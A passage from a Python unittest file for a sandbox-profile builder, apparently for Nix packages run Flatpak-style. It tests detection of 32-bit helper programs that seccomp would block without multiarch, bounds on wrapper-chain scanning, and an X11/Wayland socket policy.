            interp = self.store + "l-glibc-i686/lib/ld-linux.so.2"
        return _elf32(e_type, machine, interp)

    @contextlib.contextmanager
    def store_paths(self):
        """Wrapper exec targets name paths under the fake store (the
        scanner's patterns match /nix/store/ paths)."""
        import re

        names = ("PATH_RE", "SCRIPT_CMD_RE", "CWRAPPER_RE")
        old = {n: getattr(D, n) for n in names}
        fake = re.escape(self.store.encode())
        try:
            for n in names:
                setattr(D, n, re.compile(old[n].pattern.replace(b"/nix/store/", fake)))
            yield
        finally:
            for n in names:
                setattr(D, n, old[n])

    def test_compat_program(self):
        n = iter(range(100))

        def f(data, m=D.EM_386):
            return D.compat_program(self.put(f"x-t/f{next(n)}", data), m, self.store)

        self.assertTrue(f(self.elf32()))  # i386 ET_DYN (PIE) with ld-linux.so.2
        self.assertTrue(f(self.elf32(e_type=2)))  # ET_EXEC
        self.assertTrue(f(self.elf32(machine=D.EM_ARM), D.EM_ARM))  # arm on aarch64
        # the loader of the real store by default
        self.assertTrue(D.compat_program(self.put("x-t/store", _elf32()), D.EM_386))
        # a loader outside the store: outside FHS mode the sandbox has no
        # /lib, so execve() fails (ENOENT) before any 32-bit system call;
        # multiarch would not make it run
        self.assertFalse(f(self.elf32(interp="/lib/ld-linux.so.2")))
        self.assertFalse(
            f(self.elf32(machine=D.EM_ARM, interp="/lib/ld-linux-armhf.so.3"), D.EM_ARM)
        )
        self.assertFalse(f(self.elf32(machine=D.EM_ARM, interp="/system/bin/linker"), D.EM_ARM))
        self.assertFalse(f(self.elf32(interp="lib/ld-linux.so.2")))
        self.assertFalse(D.compat_program(self.put("x-t/fake", self.elf32()), D.EM_386))
        # a statically linked image (an iPXE boot ROM): no program the app runs
        self.assertFalse(f(self.elf32(interp=None)))
        # a relocatable object (a GRUB module with the executable bit)
        self.assertFalse(f(self.elf32(e_type=1)))
        # another 32-bit machine than the filter's extra arch
        self.assertFalse(f(self.elf32(machine=D.EM_ARM)))
        self.assertFalse(f(self.elf32(), D.EM_ARM))
        # 64-bit, not ELF, truncated, missing
        self.assertFalse(f(_elf_with_interp(2, "/lib64/ld-linux-x86-64.so.2")))
        self.assertFalse(f(b"#!/bin/sh\nexec true\n"))
        self.assertFalse(f(self.elf32()[:19]))
        self.assertFalse(f(self.elf32()[:60]))  # header, program headers cut off
        self.assertFalse(D.compat_program(self.store + "x-t/missing", D.EM_386))
        self.assertEqual(D.COMPAT_MACHINE, {"x86_64": D.EM_386, "aarch64": D.EM_ARM})

    def test_own_package(self):
        prog = self.put("a-app/bin/app", _elf_with_interp(2, "/lib64/ld-linux-x86-64.so.2"))
        helper = self.put("a-app/lib/app/helper32", self.elf32())
        self.put("a-app/lib/app/rom.bin", self.elf32(interp=None))  # static image
        self.put("a-app/lib/app/mod.module", self.elf32(e_type=1))  # relocatable
        self.put("a-app/lib/app/libarm.so", self.elf32(machine=D.EM_ARM), 0o444)
        # a prebuilt program for another distribution: cannot start here
        self.put("a-app/lib/app/host32", self.elf32(interp="/lib/ld-linux.so.2"))
        s = D.ExecScanner(store=self.store)
        self.assertEqual(s.compat_programs([prog], D.EM_386), ([helper], False))
        # the program itself
        self.assertEqual(s.compat_programs([helper], D.EM_386), ([helper], False))
        # no 32-bit program at all: nothing (which proves nothing)
        plain = self.put("b-app/bin/app", _elf_with_interp(2, "/lib64/ld-linux-x86-64.so.2"))
        self.assertEqual(s.compat_programs([plain], D.EM_386), ([], False))
        self.assertEqual(s.compat_programs([], D.EM_386), ([], False))
        # outside the store
        out = os.path.join(self.tmp.name, "helper32")
        with open(out, "wb") as fh:
            fh.write(self.elf32())
        self.assertEqual(s.compat_programs([out], D.EM_386), ([], False))

    def test_other_packages(self):
        """A package the app only links against or names is not searched;
        the package of a program a wrapper execs is."""
        h1, h2, h3 = "a" * 32, "b" * 32, "c" * 32
        self.put(h3 + "-lib/lib/libfoo.so", self.elf32(), 0o444)
        self.put(h3 + "-lib/bin/tool32", self.elf32())
        real = self.put(h2 + "-real/bin/real", _elf_with_interp(2, "/lib64/ld.so"))
        helper = self.put(h2 + "-real/libexec/real/helper32", self.elf32())
        with self.store_paths():
            # LD_LIBRARY_PATH names the library package, the exec line the
            # real program
            script = self.put(
                h1 + "-app/bin/app",
                f"#!/bin/sh\nexport LD_LIBRARY_PATH={self.store}{h3}-lib/lib\n"
                f'exec {real} "$@"\n'.encode(),
            )
            s = D.ExecScanner(store=self.store)
            self.assertEqual(s.compat_programs([script], D.EM_386), ([helper], False))
            # only named, not run: not followed
            named = self.put(
                h1 + "-named/bin/app",
                f"#!/bin/sh\nexport HELPER={real}\nexec python3 -m app\n".encode(),
            )
            s = D.ExecScanner(store=self.store)
            self.assertEqual(s.compat_programs([named], D.EM_386), ([], False))

    def test_limit_and_cut(self):
        prog = self.put("a-app/bin/app", _elf_with_interp(2, "/lib64/ld.so"))
        many = [self.put(f"a-app/lib/h{i}", self.elf32()) for i in range(3)]
        s = D.ExecScanner(store=self.store)
        self.assertEqual(s.compat_programs([prog], D.EM_386, limit=2), (many[:2], True))
        self.assertEqual(s.compat_programs([prog], D.EM_386, limit=3), (many, False))
        self.assertEqual(s.compat_programs([prog], D.EM_386), (many, False))
        # a bound of the package walk (too deep) says there may be more
        self.put("d-app/bin/app", b"#!/bin/sh\n")
        self.put("d-app/" + "d/" * (D.OWN_DEPTH + 1) + "deep32", self.elf32())
        s = D.ExecScanner(store=self.store)
        self.assertEqual(s.compat_programs([self.store + "d-app/bin/app"], D.EM_386), ([], True))

    def test_scan_budget(self):
        """The search stays within the program scans' bounds: files per
        detection (MAX_WINDOW_FILES) and files per package (MAX_PLUGINS);
        hitting either says there may be more."""
        prog = self.put("a-app/bin/app", _elf_with_interp(2, "/lib64/ld.so"))
        for i in range(6):
            self.put(f"a-app/lib/x{i}.so", _elf_with_interp(2, "/lib64/ld.so"), 0o444)
        last = self.put("a-app/lib/zz/helper32", self.elf32())
        for name, value in (("MAX_WINDOW_FILES", 3), ("MAX_PLUGINS", 3)):
            old = getattr(D, name)
            setattr(D, name, value)
            try:
                s = D.ExecScanner(store=self.store)
                found, cut = s.compat_programs([prog], D.EM_386)
            finally:
                setattr(D, name, old)
            self.assertTrue(cut, name)
            self.assertNotIn(last, found, name)
        s = D.ExecScanner(store=self.store)
        self.assertEqual(s.compat_programs([prog], D.EM_386), ([last], False))
        # the bound also holds for the programs and the wrapper chain
        progs = [self.put(f"p{i}-app/bin/app", b"#!/bin/sh\n") for i in range(4)]
        progs.append(self.put("p9-app/bin/app32", self.elf32()))
        old = D.MAX_WINDOW_FILES
        D.MAX_WINDOW_FILES = 3
        try:
            s = D.ExecScanner(store=self.store)
            self.assertEqual(s.compat_programs(progs, D.EM_386), ([], True))
        finally:
            D.MAX_WINDOW_FILES = old

    def test_wrapper_bounds(self):
        """Wrapper chains: at most MAX_CHAIN hops, at most FOLLOW_MAX store
        paths out of one wrapper (both set `cut`); a script over SCRIPT_MAX
        or an ELF file over SMALL_ELF is no wrapper and is not read whole."""

        def h(i, name):  # a store path name the scanner's patterns match
            return f"{i:032d}-{name}"

        real = self.put(h(1, "real") + "/bin/real", _elf_with_interp(2, "/lib64/ld.so"))
        helper = self.put(h(1, "real") + "/libexec/helper32", self.elf32())
        with self.store_paths():
            nxt = real
            chain = []
            for i in range(D.MAX_CHAIN + 1):
                nxt = self.put(
                    h(10 + i, "wrap") + "/bin/app", f'#!/bin/sh\nexec {nxt} "$@"\n'.encode()
                )
                chain.insert(0, nxt)
            # MAX_CHAIN hops reach the program; one more is cut
            s = D.ExecScanner(store=self.store)
            self.assertEqual(s.compat_programs([chain[1]], D.EM_386), ([helper], False))
            s = D.ExecScanner(store=self.store)
            self.assertEqual(s.compat_programs([chain[0]], D.EM_386), ([], True))
            # more store programs than FOLLOW_MAX: the list is cut
            n = D.FOLLOW_MAX + 8
            tools = [
                self.put(h(100 + i, "tool") + "/bin/tool", b"#!/bin/sh\n") for i in range(n - 1)
            ]
            tools.append(real)
            many = self.put(
                h(2, "many") + "/bin/app",
                b"#!/bin/sh\n" + b"".join(f"{t} || true\n".encode() for t in tools),
            )
            s = D.ExecScanner(store=self.store)
            self.assertEqual(s.compat_programs([many], D.EM_386), ([], True))
            # a script over SCRIPT_MAX: not followed (a positive control at
            # the bound)
            line = f'#!/bin/sh\nexec {real} "$@"\n'.encode()
            at = self.put(h(3, "at") + "/bin/app", line + b"#" * (D.SCRIPT_MAX - len(line)))
            big = self.put(h(4, "big") + "/bin/app", line + b"#" * (D.SCRIPT_MAX - len(line) + 1))
            s = D.ExecScanner(store=self.store)
            self.assertEqual(s.compat_programs([at], D.EM_386), ([helper], False))
            s = D.ExecScanner(store=self.store)
            self.assertEqual(s.compat_programs([big], D.EM_386), ([], False))
            # an ELF file over SMALL_ELF: no binary wrapper
            elf = _elf_with_interp(2, "/lib64/ld.so") + b"\0" + real.encode() + b"\0"
            at = self.put(h(5, "at") + "/bin/app", elf + b"\0" * (D.SMALL_ELF - len(elf)))
            big = self.put(h(6, "big") + "/bin/app", elf + b"\0" * (D.SMALL_ELF - len(elf) + 1))
            s = D.ExecScanner(store=self.store)
            self.assertEqual(s.compat_programs([at], D.EM_386), ([helper], False))
            s = D.ExecScanner(store=self.store)
            self.assertEqual(s.compat_programs([big], D.EM_386), ([], False))

    def test_report_check(self):
        """One CHECK per program named, one more when the search was cut,
        nothing when none was found, multiarch was granted (null) or the
        group is not sandboxed."""
        from flatnix_mkprofile.cli import _row_lines

        g = {"appId": "io.example.App", "method": "metainfo", "source": "flathub"}
        r = {"package": "app-1.0", "pname": "app", "decision": "wrapped", "reason": None}

        def text(**kw):
            return "\n".join(_row_lines(r | {"groups": [g | kw]}))

        one = text(compatPrograms={"programs": ["lib/app/helper32"], "cut": False})
        self.assertIn(
            "CHECK: lib/app/helper32 is a 32-bit program: without multiarch seccomp"
            " kills it (Bad system call). Add --allow=multiarch if it must run"
            ' (apps.app.permissions = [ "--allow=multiarch" ]), which also turns'
            " off socket-family filtering and allows modify_ldt"
            " (docs/security-tradeoffs.md 1.3)",
            one,
        )
        self.assertNotIn("stopped at a bound", one)
        two = text(compatPrograms={"programs": ["lib/a32", "libexec/b32"], "cut": True})
        self.assertIn("CHECK: lib/a32 is a 32-bit program:", two)
        self.assertIn("CHECK: libexec/b32 is a 32-bit program:", two)
        self.assertIn("NOTE: the search for 32-bit programs stopped at a bound", two)
        # multiarch granted only under a condition
        cond = text(
            compatPrograms={"programs": ["lib/a32"], "cut": False, "onlyIf": ["has-wayland"]}
        )
        self.assertIn(
            "CHECK: lib/a32 is a 32-bit program: multiarch is granted only if has-wayland,"
            " and where it is not, seccomp kills it (Bad system call). Add"
            " --allow=multiarch if it must always run"
            ' (apps.app.permissions = [ "--allow=multiarch" ]), which also turns'
            " off socket-family filtering and allows modify_ldt"
            " (docs/security-tradeoffs.md 1.3)",
            cond,
        )
        # no positive evidence: no CHECK and no "likely safe" hint
        for kw in (
            {},
            {"compatPrograms": None},
            {"compatPrograms": {"programs": [], "cut": False}},
            {"compatPrograms": {"programs": [], "cut": True}},
            {
                "compatPrograms": {"programs": ["lib/a32"], "cut": False},
                "passthrough": "excluded",
            },
        ):
            out = text(**kw)
            self.assertNotIn("32-bit program", out, kw)
            self.assertNotIn("likely safe", out, kw)

    def test_plan_only_without_multiarch(self):
        """Plan.compat_programs: searched for non-FHS groups whose final
        features have no multiarch grant; never changes the context."""
        prog = self.put("a-app/bin/app", _elf_with_interp(2, "/lib64/ld.so"))
        self.put("a-app/lib/app/helper32", self.elf32())
        old = W.STORE
        set_store(self.store.rstrip("/"))
        self.addCleanup(set_store, old)
        p = W.Plan.__new__(W.Plan)
        p.fhs = FM.FhsMode(None, None)
        p.arch = "x86_64"
        p.self_roots = {self.store + "a-app"}
        p.scanner = D.ExecScanner(store=self.store)
        it = type("I", (), {"path": prog})()
        g = type("G", (), {"bins": [it], "desktops": [], "autostart": [], "owners": {W.SELF}})()
        g.app_id = "io.example.App"

        def ctx(*args):
            c = C.Context()
            c.merge(C.parse_finish_args(list(args)))
            return c

        err = io.StringIO()
        with contextlib.redirect_stderr(err):
            c = ctx("--share=network")
            before = c.features.profile_list()
            self.assertEqual(
                p.compat_programs(g, c), {"programs": ["lib/app/helper32"], "cut": False}
            )
            self.assertEqual(c.features.profile_list(), before)
        self.assertIn("io.example.App: 32-bit programs without multiarch", err.getvalue())
        self.assertIn("Bad system call", err.getvalue())
        # multiarch granted: not searched
        self.assertIsNone(p.compat_programs(g, ctx("--allow=multiarch")))
        c = ctx("--allow=multiarch")
        c.merge(C.parse_finish_args(["--disallow=multiarch"]))
        with contextlib.redirect_stderr(io.StringIO()):
            self.assertEqual(p.compat_programs(g, c)["programs"], ["lib/app/helper32"])
        # granted only under a condition: searched, and the conditions named
        # (where a condition is false at run time, the filter is off)
        err = io.StringIO()
        with contextlib.redirect_stderr(err):
            self.assertEqual(
                p.compat_programs(
                    g,
                    ctx("--allow-if=multiarch:has-wayland", "--allow-if=multiarch:!has-usb-device"),
                ),
                {
                    "programs": ["lib/app/helper32"],
                    "cut": False,
                    "onlyIf": ["!has-usb-device", "has-wayland"],
                },
            )
        self.assertIn("multiarch only if !has-usb-device, has-wayland", err.getvalue())
        # the scanner's cut reaches the report
        real = D.ExecScanner.compat_programs
        D.ExecScanner.compat_programs = lambda s, progs, m: real(s, progs, m, limit=0)
        self.addCleanup(setattr, D.ExecScanner, "compat_programs", real)
        p.scanner = D.ExecScanner(store=self.store)
        with contextlib.redirect_stderr(io.StringIO()):
            self.assertEqual(p.compat_programs(g, ctx()), {"programs": [], "cut": True})
        D.ExecScanner.compat_programs = real
        p.scanner = D.ExecScanner(store=self.store)
        # a multi-arch FHS root gets multiarch with the root; a single-arch
        # one has no 32-bit loader in /lib, but a program whose loader is a
        # store path still starts there: searched
        p.fhs = FM.FhsMode({"rootfs": "/nix/store/r", "multiArch": True}, None)
        self.assertIsNone(p.compat_programs(g, ctx()))
        p.fhs = FM.FhsMode({"rootfs": "/nix/store/r", "multiArch": False}, None)
        with contextlib.redirect_stderr(io.StringIO()):
            self.assertEqual(p.compat_programs(g, ctx())["programs"], ["lib/app/helper32"])
        # arches without a 32-bit companion: not searched
        p.fhs, p.arch = FM.FhsMode(None, None), "riscv64"
        self.assertIsNone(p.compat_programs(g, ctx()))

    def test_build_permissions_reads_final_features(self):
        """The search follows the user's overrides (after every layer) and
        leaves the features as they are."""
        for perms, want in (
            ([], {"programs": [], "cut": False}),
            (["--allow=multiarch"], None),
            (
                ["--allow-if=multiarch:has-wayland"],
                {"programs": [], "cut": False, "onlyIf": ["has-wayland"]},
            ),
            (["--allow=multiarch", "--disallow=multiarch"], {"programs": [], "cut": False}),
        ):
            p, g = DisplayPolicyLayer.plan(self, overrides={"fake": {"permissions": perms}})
            _s, _l, out, _e, _c = p.build_permissions(g)
            self.assertEqual(g.compat_programs, want, perms)
            feats = out["context"]["features"]
            self.assertEqual("multiarch" in feats, perms == ["--allow=multiarch"], perms)


class X11Policy(unittest.TestCase):
    """docs/wayland-only.md 2: the policy transform over the socket classes
    of the Flathub database (section 1) and the build_permissions layer."""

    @staticmethod
    def ctx(*sockets, network=False):
        c = C.Context()
        # DB-style load: several sockets in one layer (x11 next to
        # fallback-x11 is possible there, unlike in one finish-args merge)
        c.sockets.from_strv(list(sockets))
        if network:
            c.merge(C.parse_finish_args(["--share=network"]))
        return c

    def run_policy(self, sockets, mode):
        c = self.ctx(*sockets)
        action = C.apply_x11_policy(c, mode)
        return action, c.sockets.profile_list()

    def test_db_classes(self):
        P = self.run_policy
        # wayland + fallback-x11: nothing to do in any mode but deny
        for mode in ("flatpak", "wayland-preferred"):
            self.assertEqual(P(["fallback-x11", "wayland"], mode)[0], "none")
        self.assertEqual(P(["fallback-x11", "wayland"], "deny"), ("denied", ["wayland"]))
        # wayland + x11 + fallback-x11: fallback-x11 already wins
        self.assertEqual(
            P(["fallback-x11", "wayland", "x11"], "wayland-preferred"),
            ("none", ["fallback-x11", "wayland", "x11"]),
        )
        # wayland + x11: the affected class
        self.assertEqual(
            P(["wayland", "x11"], "wayland-preferred"),
            ("fallback", ["fallback-x11", "wayland"]),
        )
        self.assertEqual(P(["wayland", "x11"], "flatpak"), ("none", ["wayland", "x11"]))
        self.assertEqual(P(["wayland", "x11"], "deny"), ("denied", ["wayland"]))
        # x11 only: kept (CHECK), or no display under deny
        self.assertEqual(P(["x11"], "wayland-preferred"), ("kept-x11-only", ["x11"]))
        self.assertEqual(P(["x11"], "deny"), ("no-display", []))
        # fallback-x11 (+x11) without wayland
        self.assertEqual(P(["fallback-x11", "x11"], "wayland-preferred")[0], "no-display")
        self.assertEqual(P(["fallback-x11", "x11"], "flatpak")[0], "none")
        # wayland only, nothing
        for mode in C.X11_MODES:
            self.assertEqual(P(["wayland"], mode), ("none", ["wayland"]))
            self.assertEqual(P([], mode), ("none", []))

    def test_conditional_x11(self):
        c = C.parse_finish_args(["--socket=wayland", "--socket-if=x11:has-wayland"])
        self.assertEqual(C.apply_x11_policy(c, "wayland-preferred"), "fallback")
        self.assertEqual(c.sockets.profile_list(), ["fallback-x11", "wayland"])
        # conditional x11 next to fallback-x11 would still grant on its condition
        c = self.ctx("wayland", "fallback-x11")
        c.sockets.ensure("x11").set_allowed_if("has-wayland")
        self.assertEqual(C.apply_x11_policy(c, "wayland-preferred"), "fallback")
        self.assertEqual(c.sockets.profile_list(), ["fallback-x11", "wayland"])

    def test_conditional_wayland(self):
        """A conditional wayland grant is Wayland: the app gets it at launch
        when the condition holds, so raw X11 next to it is rewritten (it was
        kept as an x11-only app) and deny leaves it a display."""
        P = self.run_policy
        self.assertEqual(
            P(["if:wayland:has-wayland", "x11"], "wayland-preferred"),
            ("fallback", ["fallback-x11", "if:wayland:has-wayland"]),
        )
        self.assertEqual(
            P(["if:wayland:has-wayland", "x11"], "deny"),
            ("denied", ["if:wayland:has-wayland"]),
        )
        c = C.parse_finish_args(["--socket-if=wayland:has-wayland", "--socket=x11"])
        self.assertEqual(C.x11_grants(c), (True, "always", False))
        f = C.x11_policy_conflict
        self.assertIsNotNone(f(["if:wayland:has-wayland", "x11"], "wayland-preferred"))
        self.assertIsNone(f(["fallback-x11", "if:wayland:has-wayland"], "wayland-preferred"))

    def test_never_adds_wayland(self):
        """The policy only narrows the app's own grants: an x11-only app is
        never given wayland (no per-runtime upgrade, wayland-only.md 0)."""
        with self.assertRaises(TypeError):
            C.apply_x11_policy(self.ctx("x11"), "wayland-preferred", True)
        for mode in C.X11_MODES:
            _a, out = self.run_policy(["x11"], mode)
            self.assertNotIn("wayland", out, mode)

    def test_invalid_mode(self):
        with self.assertRaises(C.ContextError):
            C.apply_x11_policy(C.Context(), "wayland-only")

    def test_conflicts(self):
        f = C.x11_policy_conflict
        self.assertIsNone(f(["wayland", "x11"], "flatpak"))
        self.assertIsNotNone(f(["wayland", "x11"], "wayland-preferred"))
        self.assertIsNone(f(["fallback-x11", "wayland", "x11"], "wayland-preferred"))
        self.assertIsNotNone(
            f(["fallback-x11", "if:x11:has-wayland", "wayland"], "wayland-preferred")
        )
        self.assertIsNone(f(["x11"], "wayland-preferred"))
        self.assertIsNotNone(f(["fallback-x11", "wayland"], "deny"))
        self.assertIsNotNone(f(["x11"], "deny"))
        self.assertIsNone(f(["wayland"], "deny"))
        # every policy result is consistent with its own mode
        for socks in (
            ["wayland", "x11"],
            ["x11"],
            ["fallback-x11", "x11"],
            ["wayland"],
            ["if:wayland:has-wayland", "x11"],
        ):
            for mode in C.X11_MODES:
                _a, out = self.run_policy(socks, mode)
                self.assertIsNone(f(out, mode), (socks, mode, out))

    def test_conflict_conditional_fallback(self):
        """A bare name followed by `if:<name>:<cond>` is only a conditional
        grant (flatpak_permissions_from_strv): such a fallback-x11 does not
        override an unconditional x11, so the profile contradicts
        wayland-preferred (the launcher would rewrite it; the check must
        refuse it, as the Rust check does)."""
        f = C.x11_policy_conflict
        for socks in (
            ["fallback-x11", "if:fallback-x11:!has-wayland", "wayland", "x11"],
            ["if:fallback-x11:!has-wayland", "wayland", "x11"],
        ):
            self.assertIsNotNone(f(socks, "wayland-preferred"), socks)
            self.assertIsNotNone(f(socks, "deny"), socks)
        # what the policy writes: an unconditional fallback-x11
        self.assertIsNone(f(["fallback-x11", "wayland", "x11"], "wayland-preferred"))
        # x11 bare + conditional is a conditional x11: still a conflict
        self.assertIsNotNone(
            f(["fallback-x11", "wayland", "x11", "if:x11:has-wayland"], "wayland-preferred")
        )
        # a conditional fallback-x11 alone is still X11 under deny
        self.assertIsNotNone(f(["if:fallback-x11:!has-wayland", "wayland"], "deny"))
        with self.assertRaises(C.ContextError):
            f(["if:x11"], "deny")


class DisplayPolicyLayer(unittest.TestCase):
    """build_permissions: the policy:x11 layer, per-app keys."""

    def plan(
        self,
        overrides=None,
        options=None,
        kind=None,
        extra_args=None,
        client="wayland",
        fhs_env=None,
    ):
        from flatnix_mkprofile.wrap import Group, Plan

        class P(Plan):
            def __init__(self):
                self.pkg = {"name": "fake-1.0", "pname": "fake"}
                self.spec = {"profileDefaults": {"options": options or {}}}
                self.overrides = overrides or {}
                self.nix_overrides = {}
                self.fhs = FM.FhsMode(fhs_env, self.pkg)
                self.arch = "x86_64"
                self.scanner = D.ExecScanner()

            def inner_sandbox_reason(self, g):
                return (kind, "closure") if kind else (None, None)

        p = P()
        g = Group("SELF")
        g.owners = {"SELF"}
        g.app_id = "org.example.Fake"
        g.res = {"matched": False, "method": "own-id"}
        p.group_pname = lambda _g: "fake"
        # Wayland/X11 client detection (wayland-only.md 2.6): its result
        # ("wayland": Wayland window code found; "x11": none, a complete
        # search, and X11-only evidence; "none": neither; "incomplete": a
        # bound cut the search), and the groups it ran for
        p.detected = []

        def wayland_client(grp, env=None):
            p.detected.append(grp)
            x11 = None
            if client == "x11":
                x11 = {
                    "evidence": "bin/fake -> jre/lib/libawt_xawt.so",
                    "program": "jre/lib/libawt_xawt.so",
                    "symbol": "XOpenDisplay",
                }
            return {
                "found": client == "wayland",
                "evidence": "bin/fake -> gtk/lib/libgdk.so" if client == "wayland" else None,
                "programs": ["bin/fake"],
                "complete": client != "incomplete",
                "x11": x11,
            }

        p.wayland_client = wayland_client
        return p, g

    def build(self, **kw):
        p, g = self.plan(**kw)
        _source, layers, perms, _env, _ctx = p.build_permissions(g)
        self.detected = p.detected
        return g, layers, perms

    def test_default_is_wayland_preferred(self):
        g, layers, perms = self.build(overrides={"fake": {"permissions": ["--socket=x11"]}})
        self.assertEqual(g.x11["mode"], "wayland-preferred")
        self.assertEqual(g.x11["action"], "fallback")
        self.assertTrue(g.x11["userGranted"])
        self.assertEqual(layers[-1], "policy:x11=wayland-preferred")
        self.assertEqual(sorted(perms["context"]["sockets"]), ["fallback-x11", "wayland"])
        self.assertEqual(g.landlock, "auto")

    def test_x11_client_keeps_x11(self):
        """wayland-preferred, an app that declares wayland + x11, no
        Wayland window code in a complete search and an X11 client among
        what it runs: its X11 stays as declared (wayland-only.md 2.6), and
        the profile carries `flatpak` so that the launcher keeps it too."""
        wx = {"replacePermissions": True, "permissions": ["--socket=wayland", "--socket=x11"]}
        g, layers, perms = self.build(overrides={"fake": wx}, client="x11")
        self.assertEqual(g.x11["mode"], "wayland-preferred")
        self.assertEqual(g.x11["effective"], "flatpak")
        self.assertEqual(g.x11["action"], "kept-x11-client")
        self.assertEqual(g.x11["detection"]["x11"]["symbol"], "XOpenDisplay")
        self.assertFalse(g.x11["detection"]["found"])
        self.assertEqual(sorted(perms["context"]["sockets"]), ["wayland", "x11"])
        self.assertNotIn("policy:x11=wayland-preferred", layers)
        self.assertIsNone(C.x11_policy_conflict(perms["context"]["sockets"], "flatpak"))

    def test_fhs_declared_keeps_x11(self):
        """fhs.x11 = "declared" (security-tradeoffs.md 2.4): an FHS-mode app
        that declares wayland + x11 keeps its X11 under wayland-preferred,
        even where the detection would take it (Wayland code found, or an
        incomplete search), without running the detection; its profile
        carries `flatpak` so that the launcher keeps it too."""
        wx = {"replacePermissions": True, "permissions": ["--socket=wayland", "--socket=x11"]}
        for client in ("wayland", "none", "incomplete", "x11"):
            g, layers, perms = self.build(
                overrides={"fake": wx}, client=client, fhs_env={"x11": "declared"}
            )
            self.assertEqual(self.detected, [], client)
            self.assertEqual(g.x11["mode"], "wayland-preferred")
            self.assertEqual(g.x11["effective"], "flatpak")
            self.assertEqual(g.x11["action"], "kept-fhs-declared")
            self.assertNotIn("detection", g.x11)
            self.assertEqual(sorted(perms["context"]["sockets"]), ["wayland", "x11"])
            self.assertNotIn("policy:x11=wayland-preferred", layers)
            self.assertIsNone(C.x11_policy_conflict(perms["context"]["sockets"], "flatpak"))

    def test_fhs_x11_unknown_value_rejected(self):
        """A spec whose fhsEnv.x11 is neither `policy` nor `declared` (one
        written by hand, past wrapPackage.nix's own check) fails the build
        instead of falling back to either mode; a disabled fhsEnv is not
        checked."""
        base = {
            "package": {"name": "app-1.0", "outputs": {"out": "/nix/store/x-app"}},
            "launcher": "/run/flatnix-run",
            "db": {},
            "data": {},
            "shell": "/bin/sh",
        }
        for bad in ("always", "flatpak", "", None):
            with self.subTest(x11=bad), self.assertRaises(W.BuildError) as cm:
                W.Plan(dict(base, fhsEnv={"rootfs": "/nix/store/r", "x11": bad}))
            self.assertIn("fhs.x11", str(cm.exception))
        for ok in FM.FHS_X11_MODES:
            W.Plan(dict(base, fhsEnv={"rootfs": "/nix/store/r", "x11": ok}))
        W.Plan(dict(base, fhsEnv={"disabled": True, "x11": "always"}))

    def test_fhs_x11_default_unchanged(self):
        """Without fhs.x11 (the spec has no `x11` in fhsEnv, which means
        `policy`) or with `policy`, an FHS app follows the X11 policy as
        before: fallback-x11 unless the detection finds X11-only evidence."""
        wx = {"replacePermissions": True, "permissions": ["--socket=wayland", "--socket=x11"]}
        for fe in ({}, {"x11": "policy"}):
            g, _l, perms = self.build(overrides={"fake": wx}, client="wayland", fhs_env=fe)
            self.assertEqual(
                (g.x11["effective"], g.x11["action"]), ("wayland-preferred", "fallback")
            )
            self.assertEqual(len(self.detected), 1)
            self.assertEqual(sorted(perms["context"]["sockets"]), ["fallback-x11", "wayland"])
            g, _l, _p = self.build(overrides={"fake": wx}, client="x11", fhs_env=fe)
            self.assertEqual(g.x11["action"], "kept-x11-client")

    def test_fhs_declared_scope(self):
        """fhs.x11 = "declared" never widens anything else: not a non-FHS
        package, not an app's member groups outside FHS mode, not an
        explicit apps.<name>.x11 (also "wayland-preferred"), not a global
        `deny`; an app that declares only Wayland gets no X11, and one that
        declares only fallback-x11 keeps that."""
        wx = ["--socket=wayland", "--socket=x11"]
        declared = {"x11": "declared"}
        # a package outside FHS mode: the setting is not in its spec
        g, _l, perms = self.build(
            overrides={"fake": {"replacePermissions": True, "permissions": wx}}, client="wayland"
        )
        self.assertEqual(g.x11["action"], "fallback")
        # a group of the FHS package that does not run in FHS mode
        p, g = self.plan(
            overrides={"fake": {"replacePermissions": True, "permissions": wx}},
            fhs_env=declared,
        )
        g.owners = {"/nix/store/00000000000000000000000000000000-dep-1.0"}
        p.build_permissions(g)
        self.assertEqual(g.x11["action"], "fallback")
        # the per-app key wins
        for mode, action, socks in (
            ("wayland-preferred", "fallback", ["fallback-x11", "wayland"]),
            ("deny", "denied", ["wayland"]),
        ):
            g, _l, perms = self.build(
                overrides={"fake": {"replacePermissions": True, "permissions": wx, "x11": mode}},
                fhs_env=declared,
            )
            self.assertEqual((g.x11["effective"], g.x11["action"]), (mode, action))
            self.assertEqual(sorted(perms["context"]["sockets"]), socks)
        # a global deny wins
        g, _l, perms = self.build(
            overrides={"fake": {"replacePermissions": True, "permissions": wx}},
            options={"x11": "deny"},
            fhs_env=declared,
        )
        self.assertEqual(g.x11["action"], "denied")
        self.assertEqual(perms["context"]["sockets"], ["wayland"])
        # never adds X11
        for socks, action in (
            (["--socket=wayland"], "none"),
            (["--socket=wayland", "--socket=fallback-x11"], "none"),
        ):
            g, _l, perms = self.build(
                overrides={"fake": {"replacePermissions": True, "permissions": socks}},
                fhs_env=declared,
            )
            self.assertEqual(g.x11["action"], action, socks)
            self.assertNotIn("x11", perms["context"]["sockets"])

    def test_unclear_loses_x11(self):
        """Fail-closed: Wayland window code found, nothing found either
        way, or a search a bound cut short: rewritten to fallback-x11 as
        without the detection, with the detection in the manifest."""
        wx = {"replacePermissions": True, "permissions": ["--socket=wayland", "--socket=x11"]}
        for client in ("wayland", "none", "incomplete"):
            g, layers, perms = self.build(overrides={"fake": wx}, client=client)
            self.assertEqual(
                (g.x11["effective"], g.x11["action"]), ("wayland-preferred", "fallback"), client
            )
            self.assertEqual(g.x11["detection"]["found"], client == "wayland")
            self.assertIsNone(g.x11["detection"]["x11"])
            self.assertEqual(sorted(perms["context"]["sockets"]), ["fallback-x11", "wayland"])
            self.assertEqual(layers[-1], "policy:x11=wayland-preferred")

    def test_detection_only_where_it_decides(self):
        """The detection runs only when wayland-preferred would rewrite x11:
        not for x11-only apps (never upgraded), not for apps whose
        fallback-x11 already wins, not under flatpak or deny, and not when
        apps.<name>.x11 sets the policy (the per-app key wins, also an
        explicit wayland-preferred)."""
        for perms in (["--socket=x11"], ["--socket=wayland", "--socket=fallback-x11"]):
            g, _l, out = self.build(
                overrides={"fake": {"replacePermissions": True, "permissions": perms}},
                client="x11",
            )
            self.assertEqual(self.detected, [], perms)
            self.assertNotIn("detection", g.x11)
            self.assertEqual(g.x11["effective"], "wayland-preferred")
        wx = ["--socket=wayland", "--socket=x11"]
        for mode, action, socks in (
            ("wayland-preferred", "fallback", ["fallback-x11", "wayland"]),
            ("flatpak", "none", ["wayland", "x11"]),
            ("deny", "denied", ["wayland"]),
        ):
            g, _l, out = self.build(
